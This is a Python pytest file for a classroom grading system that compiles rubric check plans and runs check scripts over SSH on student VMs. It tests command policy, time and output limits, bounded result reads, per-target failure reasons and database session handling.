        ["redis-cli", "scard", "members"],
        ["redis-cli", "hget", "user:1", "name"],
        ["redis-cli", "hgetall", "user:1"],
        ["redis-cli", "config", "get", "maxmemory"],
    ],
)
def test_command_collector_still_accepts_read_only_diagnostics(argv: list[str]) -> None:
    assert _command_argv_issue(argv) is None


# ── deny pattern 不可套在標題／預期文字等資料上 ─────────────────────


def _plan(steps: list[TeacherJudgeRubricCheckStep], *, title: str) -> TeacherJudgeRubricAnalysis:
    return TeacherJudgeRubricAnalysis(
        items=[
            TeacherJudgeRubricItem(
                id="git-reset-practice",
                title=title,
                detectable="auto",
                judgement_mode="ai",
                detection_method="typed collector",
                target_node_key="web",
                check_steps=steps,
            )
        ]
    )


def test_compiler_accepts_data_that_mentions_denied_words() -> None:
    analysis = _plan(
        [
            TeacherJudgeRubricCheckStep(
                id="reset-log",
                title="Git reset 練習：service survives reboot",
                collector={"type": "command", "argv": ["git", "-C", "/srv/project", "log"], "timeout_seconds": 10},
                assertion={"type": "text_contains", "expected": "fix: repair after reboot"},
            ),
            TeacherJudgeRubricCheckStep(
                id="cleanup-log",
                title="使用 chmod 設定權限後的 cleanup 記錄",
                collector={"type": "file_text", "path": "/var/log/cleanup.log"},
                assertion={"type": "text_contains", "expected": "shutdown ok"},
            ),
        ],
        title="Git reset 與 reboot 練習",
    )

    script, policy, review, plan = compile_check_plan(analysis, target_node_key="web")

    assert policy["approved"] is True
    assert review["approved"] is True
    # 真正執行的腳本仍保留原始標題與預期文字
    assert "Git reset 練習" in script
    assert "fix: repair after reboot" in script
    assert plan["items"][0]["check_steps"][1]["collector"]["path"] == "/var/log/cleanup.log"


def test_compiler_policy_view_still_checks_localhost_urls() -> None:
    analysis = _plan(
        [
            TeacherJudgeRubricCheckStep(
                id="health",
                title="health",
                collector={
                    "type": "localhost_http",
                    "method": "GET",
                    "url": "http://127.0.0.1:8000/health",
                },
                assertion={"type": "text_contains", "expected": "ok"},
            )
        ],
        title="health",
    )
    _, policy, _, _ = compile_check_plan(analysis, target_node_key="web")
    assert policy["approved"] is True


# ── 缺漏資訊訊息不可是亂碼 ────────────────────────────────────────────


def test_missing_step_information_messages_are_readable() -> None:
    step = SimpleNamespace(collector=None, parameters={}, command_key=None)
    assert missing_step_information(step) == [  # type: ignore[arg-type]
        "要檢查的檔案、服務或記錄範圍",
        "命令逾時秒數",
    ]


# ── 遠端 result.json／stderr.log 只讀有限大小，SFTP 有 timeout ─────


class _EndlessFile:
    def __init__(self, reads: list[int | None]) -> None:
        self.reads = reads

    def __enter__(self) -> _EndlessFile:
        return self

    def __exit__(self, *args: object) -> None:
        return None

    def write(self, data: bytes) -> None:
        return None

    def read(self, size: int | None = None) -> bytes:
        self.reads.append(size)
        if size is None or size < 0:
            raise AssertionError("remote file must never be read to EOF")
        return b"x" * size


class _FakeChannel:
    def __init__(self) -> None:
        self.timeouts: list[float] = []

    def settimeout(self, value: float) -> None:
        self.timeouts.append(value)


class _FakeSFTP:
    def __init__(self) -> None:
        self.reads: list[int | None] = []
        self.channel = _FakeChannel()

    def get_channel(self) -> _FakeChannel:
        return self.channel

    def file(self, path: str, mode: str) -> _EndlessFile:
        return _EndlessFile(self.reads)

    def close(self) -> None:
        return None


class _FakeClient:
    def __init__(self) -> None:
        self.sftp = _FakeSFTP()
        self.output_limits: list[int | None] = []

    def open_sftp(self) -> _FakeSFTP:
        return self.sftp

    def close(self) -> None:
        return None


def _target(**extra: Any) -> dict[str, Any]:
    return {
        "vmid": 101,
        "host": "10.0.0.10",
        "ssh_user": "root",
        "private_key_pem": "KEY",
        "run_id": "run-1",
        "proxmox_node": "pve1",
        "resource_type": "qemu",
        **extra,
    }


def _run_fake_target(
    monkeypatch: pytest.MonkeyPatch,
    *,
    exit_code: int = 0,
    **target_extra: Any,
) -> tuple[_FakeClient, list[tuple[str, int | None]], executor.RemoteScriptResult]:
    client = _FakeClient()
    commands: list[tuple[str, int | None]] = []
    monkeypatch.setattr(executor.proxmox_ops, "get_status", lambda *args: {"status": "running"})

    def fake_exec(
        _client: Any,
        command: str,
        *,
        timeout: int | None = None,
        max_output_bytes: int | None = None,
    ) -> tuple[int, str, str]:
        commands.append((command, timeout))
        client.output_limits.append(max_output_bytes)
        return (exit_code if "script.py" in command and "rm -f" not in command else 0), "", ""

    monkeypatch.setattr(executor, "create_key_client", lambda *a, **k: client)
    monkeypatch.setattr(executor, "exec_command", fake_exec)
    result = executor._execute_target_script(
        target=_target(**target_extra), script_content="print(1)"
    )
    return client, commands, result


def test_cleanup_removes_run_parent_dir_after_vmid_dir(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _, commands, _ = _run_fake_target(monkeypatch)
    cleanup = next(command for command, _timeout in commands if command.startswith("rm -f"))
    assert "rmdir -- /tmp/campus-cloud-judge/run-1/101 2>/dev/null && " in cleanup
    assert "rmdir -- /tmp/campus-cloud-judge/run-1 2>/dev/null || true" in cleanup


def test_remote_result_read_is_bounded_and_marked_too_large(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    client, _, result = _run_fake_target(monkeypatch)

    assert client.sftp.channel.timeouts == [executor.SSH_TIMEOUT_SECONDS]
    assert client.sftp.reads == [
        executor.RAW_RESULT_LIMIT + 1,
        executor.STDERR_LIMIT + 1,
    ]
    assert result.result_too_large is True
    assert len(result.result_json_text.encode()) <= executor.RAW_RESULT_LIMIT

    target_result = executor._target_result(_target(), result)
    assert target_result["status"] == "failed"
    assert target_result["reason_code"] == "result_too_large"
    assert target_result["raw_result_json"] == ""


# ── 執行時間預算依 Check Plan 計算，逾時有專屬 reason_code ─────────


def _snapshot_with_timeouts(*timeouts: int) -> dict[str, Any]:
    return {
        "items": [
            {
                "id": "item-1",
                "check_steps": [
                    {"id": f"s{index}", "collector": {"type": "command", "timeout_seconds": value}}
                    for index, value in enumerate(timeouts)
                ],
            }
        ]
    }


def test_run_timeout_covers_plan_step_timeouts() -> None:
    assert executor.script_run_timeout_seconds({}) == executor.SSH_TIMEOUT_SECONDS
    budget = executor.script_run_timeout_seconds(_snapshot_with_timeouts(100, 100))
    assert budget > 200
    assert (
        executor.script_run_timeout_seconds(_snapshot_with_timeouts(*([300] * 10)))
        == executor.MAX_RUN_TIMEOUT_SECONDS
    )


def test_remote_execution_uses_run_budget_and_kills_on_timeout(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    budget = executor.script_run_timeout_seconds(_snapshot_with_timeouts(100, 100))
    _, commands, result = _run_fake_target(
        monkeypatch, exit_code=executor.TIMEOUT_EXIT_CODE, run_timeout_seconds=budget
    )

    run_command, channel_timeout = next(
        (command, timeout) for command, timeout in commands if "python3 script.py" in command
    )
    assert f"timeout -k 5 {budget} python3 script.py" in run_command
    assert channel_timeout is not None and channel_timeout > budget > 200

    target_result = executor._target_result(
        _target(),
        executor.RemoteScriptResult(
            exit_code=executor.TIMEOUT_EXIT_CODE,
            result_json_text="",
            stderr_text="",
        ),
    )
    assert target_result["reason_code"] == "execution_timeout"
    assert result.exit_code == executor.TIMEOUT_EXIT_CODE


# ── 每條 SSH 指令都有總時限與輸出上限，超過只讓該台失敗 ─────────────


def test_every_remote_command_is_bounded_in_time_and_output(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    client, commands, _ = _run_fake_target(monkeypatch)

    # mkdir、執行腳本、清理
    assert len(commands) == 3
    assert all(timeout is not None for _, timeout in commands)
    assert client.output_limits == [executor.SSH_OUTPUT_LIMIT_BYTES] * 3


def test_target_over_ssh_limits_fails_alone_with_clear_reason(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Any
) -> None:
    db_engine = create_engine(f"sqlite:///{tmp_path / 'executor.sqlite'}")
    SQLModel.metadata.create_all(db_engine)
    with Session(db_engine) as session:
        artifact = TeacherJudgeScriptArtifact(
            teaching_class_id=uuid.uuid4(),
            name="test",
            template_key="linux",
            rubric_snapshot_json={},
            script_content="print('x')",
            status=TeacherJudgeScriptStatus.approved,
        )
        session.add(artifact)
        session.flush()
        run = TeacherJudgeScriptRun(
            artifact_id=artifact.id,
            target_snapshot_json={
                "targets": [{"vmid": 101}, {"vmid": 102}, {"vmid": 103}]
            },
        )
        session.add(run)
        session.commit()
        run_id = run.id

    def fake_ssh(*, target: dict[str, Any], script_content: str) -> executor.RemoteScriptResult:
        if target["vmid"] == 101:
            raise SSHCommandTimeoutError(75)
        if target["vmid"] == 102:
            raise SSHOutputTooLargeError("stderr", executor.SSH_OUTPUT_LIMIT_BYTES)
        return executor.RemoteScriptResult(
            0,
            json.dumps(
                {
                    "schema_version": "teacher_judge_result.v1",
                    "metadata": {"timestamp": "2026-10-12T00:00:00Z", "platform": "linux"},
                    "summary": "done",
                    "checks": [{"id": "check", "title": "Check", "status": "pass"}],
                    "errors": [],
                }
            ),
            "",
        )

    monkeypatch.setattr(executor, "engine", db_engine)
    monkeypatch.setattr(executor, "_live_running_by_vmid", lambda: {})
    monkeypatch.setattr(
        executor, "_resolve_runtime_target", lambda **kwargs: dict(kwargs["target"])
    )
    monkeypatch.setattr(executor, "_execute_target_script", fake_ssh)

    collected = executor._execute_targets(run_id)
    assert collected is not None
    executor._save_results(run_id, collected.results)

    with Session(db_engine) as session:
        stored = session.get(TeacherJudgeScriptRun, run_id)
        assert stored is not None
        assert stored.status == TeacherJudgeScriptRunStatus.completed
        by_vmid = {item["vmid"]: item for item in stored.results_document["targets"]}
        assert by_vmid[101]["status"] == "failed"
        assert by_vmid[101]["reason_code"] == "execution_timeout"
        assert "75" in by_vmid[101]["validation"]["error"]
        assert by_vmid[102]["status"] == "failed"
        assert by_vmid[102]["reason_code"] == "output_too_large"
        assert "1 MB" in by_vmid[102]["validation"]["error"]
        assert by_vmid[103]["status"] == "completed"
        assert stored.result_summary_json["completed"] == 1
        assert stored.result_summary_json["failed"] == 2


# ── SSH fan-out 期間不可佔著 DB 交易 ──────────────────────────────


def test_execute_targets_releases_db_session_before_ssh(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Any
) -> None:
    db_engine = create_engine(f"sqlite:///{tmp_path / 'executor.sqlite'}")
    SQLModel.metadata.create_all(db_engine)
    with Session(db_engine) as session:
        artifact = TeacherJudgeScriptArtifact(
            teaching_class_id=uuid.uuid4(),
            name="test",
            template_key="linux",
            rubric_snapshot_json=_snapshot_with_timeouts(100, 100),
            policy_check_result_json={"coverage": {"mappings": [
                {"check_id": "check", "rubric_item_ids": ["item"]},
            ]}},
            script_content="print('x')",
            status=TeacherJudgeScriptStatus.approved,
        )
        session.add(artifact)
        session.flush()
        run = TeacherJudgeScriptRun(
            artifact_id=artifact.id,
            target_snapshot_json={"targets": [{"vmid": 101}]},
        )
        session.add(run)
        session.commit()
        run_id = run.id

    opened: list[Session] = []

    def tracked_session(*args: Any, **kwargs: Any) -> Session:
        session = Session(*args, **kwargs)
        opened.append(session)
        return session

    seen: dict[str, Any] = {}

    def fake_ssh(*, target: dict[str, Any], script_content: str) -> executor.RemoteScriptResult:
        seen["open_transactions"] = [s for s in opened if s.in_transaction()]
        seen["script_content"] = script_content
        seen["run_timeout_seconds"] = target.get("run_timeout_seconds")
        seen["expected_check_ids"] = target.get("expected_check_ids")
        return executor.RemoteScriptResult(
            0,
            json.dumps(
                {
                    "schema_version": "teacher_judge_result.v1",
                    "metadata": {"timestamp": "2026-09-27T00:00:00Z", "platform": "linux"},
                    "summary": "done",
                    "checks": [{"id": "check", "title": "Check", "status": "pass"}],
                    "errors": [],
                }
            ),
            "",
        )

    monkeypatch.setattr(executor, "engine", db_engine)
    monkeypatch.setattr(executor, "Session", tracked_session)
    monkeypatch.setattr(executor, "_live_running_by_vmid", lambda: {})
    monkeypatch.setattr(
        executor, "_resolve_runtime_target", lambda **kwargs: dict(kwargs["target"])
    )
    monkeypatch.setattr(executor, "_execute_target_script", fake_ssh)

    collected = executor._execute_targets(run_id)

    assert collected is not None
    assert collected.results[0]["status"] == "completed"
    assert seen["open_transactions"] == []
    assert seen["script_content"] == "print('x')"
    assert seen["run_timeout_seconds"] > 200
    assert seen["expected_check_ids"] == ["check"]
    with Session(db_engine) as session:
        stored = session.get(TeacherJudgeScriptRun, run_id)
        assert stored is not None
        assert stored.status == TeacherJudgeScriptRunStatus.running
        assert stored.progress_json["stage"] == "finalizing"


# ── script set 清單與單筆查詢的節點顯示名稱一致 ─────────────────────


def test_list_artifact_sets_uses_machine_display_names(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    session = make_session()
    class_id = uuid.uuid4()
    judge_session_id = uuid.uuid4()
    set_id = uuid.uuid4()
    artifact = TeacherJudgeScriptArtifact(
        artifact_set_id=set_id,
        target_node_key="web",
        teaching_class_id=class_id,
        session_id=judge_session_id,
        name="期中檢查 · web",
        template_key="linux",
        rubric_snapshot_json={"items": []},
        source_file_snapshot_json={},
        script_content="print('x')",
        source=TeacherJudgeScriptSource.ai_generated,
        status=TeacherJudgeScriptStatus.approved,
        policy_check_result_json={"approved": True},
        ai_review_result_json={"approved": True},
    )
    session.add(artifact)
    session.commit()
    monkeypatch.setattr(
        script_artifact_service,
        "load_class_machine_nodes",
        lambda _session, _class_id: [
            SimpleNamespace(node_key="web", name="Web 伺服器", sort_order=0)
        ],
    )

    listed = script_artifact_service.list_artifact_sets(
        session=session, teaching_class_id=class_id, session_id=judge_session_id
    )
    single = script_artifact_service.get_artifact_set(
        session=session, teaching_class_id=class_id, artifact_set_id=set_id
    )

    assert [child.name for child in listed[0].children] == ["期中檢查 · Web 伺服器"]
    assert [child.name for child in single.children] == ["期中檢查 · Web 伺服器"]
